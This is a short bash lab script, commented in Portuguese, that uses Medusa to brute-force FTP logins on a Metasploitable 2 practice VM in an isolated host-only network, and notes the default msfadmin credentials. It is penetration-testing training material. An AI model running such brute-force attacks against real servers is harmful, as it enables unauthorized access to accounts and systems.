#!/bin/bash
# Força bruta em FTP com Medusa
# Ambiente: laboratório isolado (rede host-only VirtualBox)
# Alvo: Metasploitable 2

ALVO="192.168.56.102"

echo "[*] Iniciando força bruta FTP contra $ALVO"
medusa -h "$ALVO" -U ../wordlists/usuarios.txt -P ../wordlists/senhas.txt -M ftp

# Validação manual após encontrar credencial válida:
# ftp $ALVO
# login: msfadmin / senha: msfadmin
